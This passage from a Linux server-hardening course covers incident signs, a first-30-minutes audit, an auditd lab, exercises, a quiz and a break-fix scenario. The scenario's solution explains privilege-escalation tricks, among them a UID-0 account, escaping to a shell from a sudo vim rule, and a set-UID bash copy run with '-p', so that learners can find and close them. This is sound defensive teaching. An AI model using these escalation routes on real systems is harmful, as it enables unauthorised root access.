**The server sends spam.** Hold the mails, but do not delete them, because they are evidence. `mailq` shows the queue, and `sudo postcat -q ID` shows one mail with its header. With PHP, the line `X-PHP-Originating-Script` even names the script, but only if `mail.add_x_header = On` was set in `php.ini` before. The usual value is `Off`. Then compare the times with the POST requests in the log of the web server, and look for new files in the web directory.

**`sshd` itself was exchanged.** `dpkg -V openssh-server` shows a `5` (another checksum) beside `/usr/sbin/sshd`, or beside `sshd-session` or `sshd-auth` in `/usr/lib/openssh/`. In new versions, these two handle the password. Such a program can write down each password and let the attacker in without a line in the log. So all passwords that were typed there count as stolen. Nobody logs in there any more with a password or with agent forwarding.

## Worked example

**Problem:** you take over a server that nobody knows any more. What do you check in the first 30 minutes?

1. **Doors:** `sudo ss -tulpn`. A database listens on `0.0.0.0:5432`. Does anybody need it from outside? The application runs on the same machine, so no. It gets `127.0.0.1`.
2. **People:** `awk -F: '$3 == 0 || $3 >= 1000' /etc/passwd` lists root accounts and humans. Two of them have left the company. We lock and expire both.
3. **Keys:** `sudo find / -xdev -name authorized_keys` finds one for a service account. Nobody knows the key. It is removed after we have asked, and we keep a copy.
4. **Root rights:** `sudo -l -U deploy` shows `NOPASSWD: ALL`. We replace it with the two commands that the job needs.
5. **Strange programs:** the set-UID and world-writable searches from above. Nothing unknown.
6. **Updates:** `apt list --upgradable` shows 140 packages. Unattended upgrades were off. We plan a restart for the evening.
7. **Record:** install auditd, send logs away. From now on, we know who changes what.
8. **Write it down:** what we found, what we changed, and what is still open.

The order matters: first what can be reached from outside, then accounts, then everything on the inside.

## Demo lab

You need `sudo apt install auditd`. Use a virtual machine for this lab. Files are in
[`labs/linux/26-hardening`](https://github.com/prasaisushant/learn/tree/main/labs/linux/26-hardening).

1. `sudo ./setup.sh`. Expected: `Ready: user lab-mia, and audit rules lab-accounts and lab-sudo`.
2. `sudo auditctl -l`. Expected: two rules with these keys. The kernel shows a long list of system calls in them.
3. `sudo chage -l lab-mia`. Expected: `Password expires : never`.
4. `sudo chage -M 90 -W 7 lab-mia`, then `sudo passwd -S lab-mia`. Expected: `L`, and the numbers `0 90 7 -1`.
5. `sudo ausearch -k lab-accounts -i | grep -E 'comm=|auid='`. Create a user with `sudo useradd lab-x` and search again. Expected: `comm=useradd` with your own name as `auid`. Remove it with `sudo userdel lab-x`.
6. `sudo sshd -T | grep -i permitrootlogin`. What does your server allow?
7. Leave it running for the break-fix scenario. At the end, run `sudo ./teardown.sh`.

## Exercises

**Recall**

1. What is the difference between `required` and `requisite` in PAM?
2. What does `auid` show in an audit record?
3. Why is membership in the group `docker` the same as root?

**Apply**

4. Let the account `temp1` end on 31 March 2027.
5. Write an audit rule that records changes to `/etc/ssh/sshd_config`.
6. Find all programs with the set-UID bit that belong to no package.

**Troubleshoot**

7. You locked a user with `passwd -l`, but the person still logs in. Why?
8. After three wrong passwords, a user is locked. The help desk needs it solved now. Which command?
9. `ausearch -k accounts` finds nothing in a cron job, but works by hand. Why?

**Design**

10. A support team must restart one service and read its logs. Write the rights.
11. You have one day to harden 50 equal web servers. What do you do first, and how do you keep it that way?
12. Which events of a server would you send to a central system, and on which would you wake somebody at night?

<details>
<summary>Solutions</summary>

1. Both must succeed. After a failed `requisite`, PAM stops at once. After a failed `required`, the other lines still run.
2. The user who logged in, also after `sudo` or `su`.
3. A member can start a container that mounts the whole disk of the host, and can change any file there as root.
4. `sudo chage -E 2027-03-31 temp1`
5. `-a always,exit -F arch=b64 -F path=/etc/ssh/sshd_config -F perm=wa -F key=sshd` in `/etc/audit/rules.d/`, then `sudo augenrules --load`.
6. `sudo find / -xdev -perm -4000 -type f -exec dpkg -S {} \;` prints "no path found" for them.
7. They use an SSH key. Expire the account: `sudo usermod --expiredate 1 NAME`.
8. `sudo faillock --user NAME --reset`. Also ask if it really was this person.
9. Without a terminal, `ausearch` reads from standard input. Add `--input-logs`.
10. A `sudo` rule for `/usr/bin/systemctl restart app.service` for a group. For the logs, the group `systemd-journal` is enough, or a second rule with the complete command. No `*`, and no editor.
11. First what can be reached from outside: ports, SSH without passwords, updates. Put it into Ansible or a new image, not by hand. Run the same playbook regularly, and report differences.
12. Send: logins, sudo, audit records, changes of accounts, firewall. Wake somebody for: a new account with number 0, a login of root, a changed system program, and when a server **stops sending logs**.

</details>

## Break-fix scenario

Time limit: 25 minutes. Run `sudo ./break.sh` after `sudo ./setup.sh`.

**What the user reports:** "Our audit says that there are four ways for a normal user to become root on this
server. They did not say which." Find all four, explain why each one works, and close them.

<details>
<summary>Solution</summary>

1. **A second root:** `awk -F: '$3 == 0' /etc/passwd` shows `lab-support` with the number 0. The kernel looks only at the number. Remove the line with `sudo vipw`, and the one in `/etc/shadow` with `sudo vipw -s`. Do not use `userdel -r`, because its home is `/root`.
2. **A wide sudo rule:** `sudo cat /etc/sudoers.d/lab-tools` allows vim to `lab-mia`. `:!bash` in vim is a root shell. Remove it: `sudo rm /etc/sudoers.d/lab-tools`.
3. **An unknown set-UID program:** the search with `-perm -4000` shows `/usr/local/bin/lab-helper`. `dpkg -S` knows no package. It is a copy of bash that belongs to root. `lab-helper -p` opens a root shell for everybody. (Without `-p`, bash gives up the foreign rights at once, so it looks harmless.) Remove it.
4. **A script that everybody can change:** the search with `-perm -0002` shows `/usr/local/bin/lab-rotate`. `grep -r lab-rotate /etc/cron*` shows that root runs it every five minutes. `sudo chmod 755 /usr/local/bin/lab-rotate`, and check its content first.

Who did it? `sudo ausearch -k lab-accounts -k lab-sudo -i` shows the times and the `auid`.

</details>

## Quiz

Select or type your answers, then check them. Aim for at least 9 of 10 before you go on.

```quiz
? A service listens on `127.0.0.1:6379`. Who can reach it?
- Everybody
+ Only programs on this machine
- Only root
! `0.0.0.0` would mean all addresses.

? An account in `/etc/passwd` has the name `backup2` and the user ID 0. What can it do?
- Only make backups
+ Everything, it is root
- Nothing, the name must be root
! The kernel looks only at the number.

? You locked a password with `passwd -l`. Can the user still log in with an SSH key?
+ Yes
- No
! Expire the account to stop every kind of login.

? Type the command that shows the password rules and dates of the user mia. Without `sudo`.
= chage -l mia
! `passwd -S mia` shows a short form.

? What does PAM do?
- It encrypts the disk
+ It decides for programs such as `sshd` and `sudo` if a login is allowed
- It is a firewall
! The files are in `/etc/pam.d/`.

? Why is a sudo rule for `/usr/bin/vim` dangerous?
- vim is slow
+ You can start a shell from vim, and it runs as root
- vim cannot open system files
! The same is true for `less`, `find`, `tar` and many others.

? Type the option of `find` that finds files with the set-UID bit.
= -perm -4000
= -perm /4000
! Compare the list with `dpkg -S`.

? In an audit record you see `uid=root auid=mia`. What happened?
- root used the account of mia
+ mia logged in and worked as root
- mia changed the password of root
! `auid` stays the same after `sudo`.

? Which step is best after somebody else had root on a server?
- Delete the strange files and go on
- Change the password of root
+ Build a new server, after saving the evidence
! You cannot be sure that you found every change.

? Why should logs also go to another machine?
+ Somebody with root can delete the local ones
- To save space
- Because journald cannot store them
! It also helps when the server is dead.
```

## Common mistakes

- **Hardening without a test.** Close the door with a second session open.
- **Copying 100 sysctl lines** from a blog. Many are already the default, and some break your network.
- **`NOPASSWD: ALL` for automation.** Name the commands.
- **Audit rules for everything.** Nobody reads 10 GB a day.
- **Permanent locks after failed logins.** They let anybody lock out your colleagues.
- **One hardened server.** The attacker takes the one that was forgotten. Automate it.
- **Moving SSH to another port as the only protection.** It makes the log shorter, but it stops nobody.

## In production

- **Images:** build a hardened image once and start all servers from it. Replace servers instead of repairing them.
- **Containers:** do not run as root, drop capabilities, use a read-only filesystem. The host still needs all points of this page.
- **Kubernetes:** auditd on the nodes sees the processes. The API server has its own audit log for changes in the cluster. You need both.
- **Cloud:** the metadata service at `169.254.169.254` gives credentials to every program on the machine. On AWS, require IMDSv2.

## Oral questions

1. *How do you harden a new server?* Strong answer: services, updates, accounts and SSH, least privilege, logs outside, and automation. In this order, with reasons. ([Fewer doors](#1-fewer-doors) and the [worked example](#worked-example))
2. *What happens when you type your password for `sudo`?* Strong answer: PAM, the lines in `common-auth`, `/etc/shadow`, `account` and `session`. ([PAM](#4-pam-who-asks-for-the-password))
3. *How can a normal user become root on a badly configured system?* Strong answer: at least four ways, and how to find each. ([From user to root](#6-from-user-to-root-the-usual-ways))
4. *Somebody changed `/etc/passwd`. How do you find out who?* Strong answer: audit rule, key, `auid`, and what to do if there was no rule. ([Record what happens](#8-record-what-happens))
5. *You think that a server was attacked. What do you do first?* Strong answer: isolate, keep evidence, inform, change secrets, rebuild. ([When it has already happened](#11-when-it-has-already-happened))

## Cheat sheet

| Task | Command |
| --- | --- |
| What listens? | `sudo ss -tulpn` |
| Accounts with root rights | `awk -F: '$3 == 0' /etc/passwd` |
| Rights of a user | `sudo -l -U NAME` |
| Password dates | `sudo chage -l NAME` |
| End an account | `sudo usermod --lock --expiredate 1 NAME` |
| Failed logins, reset | `sudo faillock --user NAME --reset` |
| Real SSH settings | `sudo sshd -T` |
| Set-UID programs | `sudo find / -xdev -perm -4000 -type f` |
| Files writable by all | `sudo find / -xdev -type f -perm -0002` |
| Changed package files | `sudo dpkg --verify` |
| Audit rules, search | `sudo auditctl -l`, `sudo ausearch -k KEY -i` |

## Primary sources

- [Ubuntu Server: security](https://documentation.ubuntu.com/server/explanation/security/)
- [CIS Benchmarks for Ubuntu](https://www.cisecurity.org/benchmark/ubuntu_linux)
- [NIST SP 800-63B: passwords](https://pages.nist.gov/800-63-4/sp800-63b.html)
- `man 5 pam.conf`, `man 8 pam_faillock`, `man 5 shadow`, `man 1 chage`
- `man 8 auditctl`, `man 8 ausearch`, `man 7 audit.rules`

```next
You see a server with the eyes of a thief now, and that is exactly why fewer thieves will get in.
Tom's account is locked **and expired**. His three keys are gone, so it no longer matters where the old laptop is. The log says that none of the 40 got in. And the script of 3:14 now lies in `/usr/local/sbin`, where only root may write. Lena has watched you. "May I ask something?" she says. "I press Enter, and a line appears. What **really** happens in between?" You begin to answer, and you stop. There are nine steps, and you have never told them to anybody.
/linux/21-how-linux-works/ | How Linux fits together
```
